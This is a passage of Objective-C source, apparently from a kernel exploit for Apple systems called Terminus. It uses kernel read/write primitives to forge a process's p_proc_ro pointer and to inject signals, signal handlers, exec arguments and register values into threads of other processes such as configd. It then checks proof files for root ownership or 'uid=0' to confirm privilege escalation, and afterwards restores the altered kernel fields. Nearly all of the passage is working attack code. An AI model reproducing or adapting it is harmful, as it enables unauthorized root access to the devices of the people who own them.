                __ATOMIC_ACQUIRE);
            int captureNotifyStatus = __atomic_load_n(
                &gRSSelfCaptureNotifyStatus, __ATOMIC_ACQUIRE);
            if (captureCall && (captureSeen || captureFlag) &&
                !captureLogged) {
                captureLogged = YES;
                BOOL pathMatch = strcmp(gRSSelfCapturedPath,
                    kRSSelfCaptureName) == 0;
                RSLog(logger,
                    @"SELF_CAPTURE seen=%d path=%s match=%d notify_status=%d capture_flag=%d",
                    captureSeen != 0, gRSSelfCapturedPath, pathMatch,
                    captureNotifyStatus, captureFlag);
            }
            if (rootFlag || (gRSSelfTest && nonrootFlag) ||
                (directNotifyCall && payloadFlag) ||
                (captureCall && captureSeen && captureFlag &&
                 strcmp(gRSSelfCapturedPath, kRSSelfCaptureName) == 0)) {
                if (captureCall) {
                    RSLog(logger,
                        @"SELF_CAPTURE_FINAL path=%s notify_status=%d capture_flag=%d",
                        gRSSelfCapturedPath, captureNotifyStatus, captureFlag);
                }
                success = YES;
                break;
            }
            NSMutableArray<NSString *> *proofPaths = [NSMutableArray array];
            if (customProofPath.length) {
                [proofPaths addObject:customProofPath];
            }
            [proofPaths addObjectsFromArray:@[
                docPath,
                [normalized stringByAppendingPathComponent:@"tmp/r"],
                @"/private/var/tmp/terminus_root_proof",
            ]];
            for (NSUInteger proofIndex = 0;
                 proofIndex < proofPaths.count; ++proofIndex) {
                NSString *proofPath = proofPaths[proofIndex];
                struct stat status = {0};
                errno = 0;
                if (stat(proofPath.fileSystemRepresentation, &status) != 0 ||
                    status.st_size < 0) {
                    int statErrno = errno;
                    if (proofIndex < 8 &&
                        lastProofStatErrno[proofIndex] != statErrno) {
                        lastProofStatErrno[proofIndex] = statErrno;
                        RSLog(logger,
                            @"PROOF_STAT pid=%u path=%@ stat=-1 errno=%d",
                            entry->pid, proofPath, statErrno);
                    }
                    continue;
                }
                uint8_t content[512] = {0};
                int fd = open(proofPath.fileSystemRepresentation, O_RDONLY);
                ssize_t amount = fd >= 0 ? read(fd, content,
                    sizeof(content) - 1) : -1;
                if (fd >= 0) close(fd);
                NSString *text = amount > 0 ?
                    [[NSString alloc] initWithBytes:content
                                             length:(NSUInteger)amount
                                           encoding:NSUTF8StringEncoding] : @"";
                text = text ?: @"";
                text = [text stringByReplacingOccurrencesOfString:@"\n"
                                                       withString:@"\\n"];
                BOOL ownerRoot = status.st_uid == 0;
                BOOL textRoot = [text containsString:@"uid=0"] ||
                    [text containsString:@"euid=0"] ||
                    [text hasPrefix:@"0"];
                RSLog(logger,
                    @"PROOF_FILE pid=%u path=%@ owner_uid=%u owner_gid=%u size=%lld mode=0%o content=%@ owner_root=%d text_root=%d getuid=%u geteuid=%u",
                    entry->pid, proofPath, status.st_uid, status.st_gid,
                    (long long)status.st_size, status.st_mode & 07777,
                    text, ownerRoot, textRoot, (unsigned)getuid(),
                    (unsigned)geteuid());
                if (ownerRoot || textRoot) {
                    success = YES;
                    break;
                }
            }
            if (success) break;
            CFAbsoluteTime now = CFAbsoluteTimeGetCurrent();
            if (now >= nextWaitLog) {
                RSLog(logger,
                    @"WAIT elapsed_s=%.1f trying_target=%u/%u name=%s configd_dlopen=%d ready=%d store=%d loops=%u",
                    now - proofStart, wakeIndex % wakeNameCount,
                    wakeNameCount, entry->name,
                    gRSConfigdWakeDlopen, gRSConfigdWakeReady,
                    gRSConfigdWakeStore, gRSConfigdWakeLoops);
                nextWaitLog = now + 5.0;
            }
            usleep(100000);
        }
        if (success) {
            if (chdirCall) {
                RSLog(logger,
                    @"CHDIR_SUCCESS pid=%u name=%s owner_root=0 self_test=0 direct_notify=0 getuid=%u geteuid=%u",
                    entry->pid, entry->name, (unsigned)getuid(),
                    (unsigned)geteuid());
            } else {
                RSLog(logger,
                    @"PROOF_SUCCESS pid=%u name=%s owner_root=%d self_test=%d direct_notify=%d getuid=%u geteuid=%u",
                    entry->pid, entry->name,
                    (gRSSelfTest || directNotifyCall) ? 0 : 1,
                    gRSSelfTest ? 1 : 0, directNotifyCall ? 1 : 0,
                    (unsigned)getuid(), (unsigned)geteuid());
            }
        } else {
            /* Never inspect or modify the injected uthread/thread after the
             * AST write: the target may have run, crashed, and been freed. */
            RSLog(logger,
                @"FAIL reason=proof_timeout pid=%u name=%s window_s=25 any_delivered=0 diag=skipped_post_injection doc=%@",
                entry->pid, entry->name, docPath);
        }

restore:
        if (!success) {
            if (targetInjectionAttempted) {
                /* The target thread may have delivered the signal and died.
                 * Do not read or write its uthread/thread/NEON/saved state. */
                if (forgedProcRo) {
                    (void)RSWrite64Robust(entry->proc + kRSProcRo,
                                          originalProcRoRaw,
                                          @"restore p_proc_ro");
                }
                RSLog(logger,
                    @"RESTORE_SKIP reason=post_injection_target_untouched forged_proc_ro_restored=%d injected=%d/%u",
                    forgedProcRo, injected[0] ? 1 : 0, chosen);
            } else {
            BOOL anyDelivered = NO;
            for (unsigned i = 0; i < chosen; ++i) {
                if (!injected[i]) continue;
                uint32_t pending = 0;
                if (RSRead32(targets[i].uthread + kRSUthreadSiglist,
                             &pending, @"restore diag pending") &&
                    (pending & targets[i].bit) == 0) {
                    anyDelivered = YES;
                }
            }
            if (!anyDelivered) {
                for (unsigned i = 0; i < chosen; ++i) {
                    if (!injected[i]) continue;
                    RSTargetThread *t = &targets[i];
                    uint32_t pending = 0;
                    uint64_t astWord = 0;
                    if (RSRead32(t->uthread + kRSUthreadSiglist,
                                 &pending, @"restore pending") &&
                        (pending & t->bit)) {
                        RSWrite32(t->uthread + kRSUthreadSiglist,
                                  pending & ~t->bit,
                                  @"clear injected uu_siglist");
                    }
                    if (RSRead64(t->thread + (kRSThreadAst & ~7ULL),
                                 &astWord, @"restore ast word")) {
                        uint32_t astShift = (kRSThreadAst & 7ULL) * 8;
                        uint64_t cleared = astWord &
                            ~(kRSAstBSDMask << astShift);
                        if (cleared != astWord) {
                            RSWrite64(t->thread + (kRSThreadAst & ~7ULL),
                                      cleared,
                                      @"clear injected AST_BSD");
                        }
                    }
                }
                if (wroteCatch) {
                    RSWrite32(entry->proc + kRSProcSigcatch, originalCatch,
                              @"restore p_sigcatch");
                }
                if (wroteMask) {
                    RSWrite32(entry->proc + kRSProcSigmask, originalMask,
                              @"restore p_sigmask");
                }
                if (wroteIgnore) {
                    RSWrite32(entry->proc + kRSProcSigignore, originalIgnore,
                              @"restore p_sigignore");
                }
                for (unsigned i = 0; i < chosen; ++i) {
                    RSTargetThread *t = &targets[i];
                    if (wroteTramp[i]) {
                        RSWrite64(t->trampAddress, t->originalTramp,
                                  @"restore ps_trampact");
                    }
                    if (wroteSigact[i]) {
                        RSWrite64(t->sigactAddress, t->originalSigact,
                                  @"restore ps_sigact");
                    }
                    if (wrotePathRegion[i]) {
                        RSWriteBytesRobust(t->pathStorage,
                                     t->originalPathRegion,
                                     pathWriteSize,
                                     @"restore path payload");
                    }
                    if (execCall && wroteExecArgv[i] &&
                        t->execArgvStorage) {
                        RSWriteBytesRobust(t->execArgvStorage,
                                     t->originalExecArgvRegion,
                                     sizeof(t->originalExecArgvRegion),
                                     @"restore exec argv neon");
                    }
                    if (execCall && wroteExecPtr[i]) {
                        uint64_t original19 = 0, original20 = 0;
                        memcpy(&original19, t->originalExecPtrRegion, 8);
                        memcpy(&original20, t->originalExecPtrRegion + 8, 8);
                        RSWrite64Fast(t->savedState +
                                          offsetof(RSSavedState64, x[19]),
                                      original19,
                                      @"restore exec x19 argv");
                        RSWrite64Fast(t->savedState +
                                          offsetof(RSSavedState64, x[20]),
                                      original20,
                                      @"restore exec x20 path");
                    }
                }
                if (forgedProcRo) {
                    RSWrite64Robust(entry->proc + kRSProcRo, originalProcRoRaw,
                              @"restore p_proc_ro");
                    RSLog(logger,
                        @"PROCRO_RESTORE proc=0x%016llx raw_ro=0x%016llx scratch_left=1",
                        entry->proc, originalProcRoRaw);
                }
                RSLog(logger, @"RESTORE_COMPLETE any_delivered=0");
            } else {
                RSLog(logger,
                    @"RESTORE_SKIP reason=signal_delivered pid=%u name=%s",
                    entry->pid, entry->name);
            }
            }
        }
        if (success && gRSSelfTest) {
            /* After the self-signal is delivered, do not issue more KRW
             * writes. The user-space helper thread has already returned
             * through the signal frame; continuing to write while the run
             * controller is about to terminate Terminus can leave an ANE
             * transaction in flight after the proc is freed, corrupting the
             * proc_task zone. The process is about to exit and its signal
             * state is torn down with it. */
            RSLog(logger, @"SELF_RESTORE_SKIP reason=signal_delivered pid=%u",
                  entry->pid);
        }
        #undef RS_FAIL_RESTORE
        return success;
    }
}
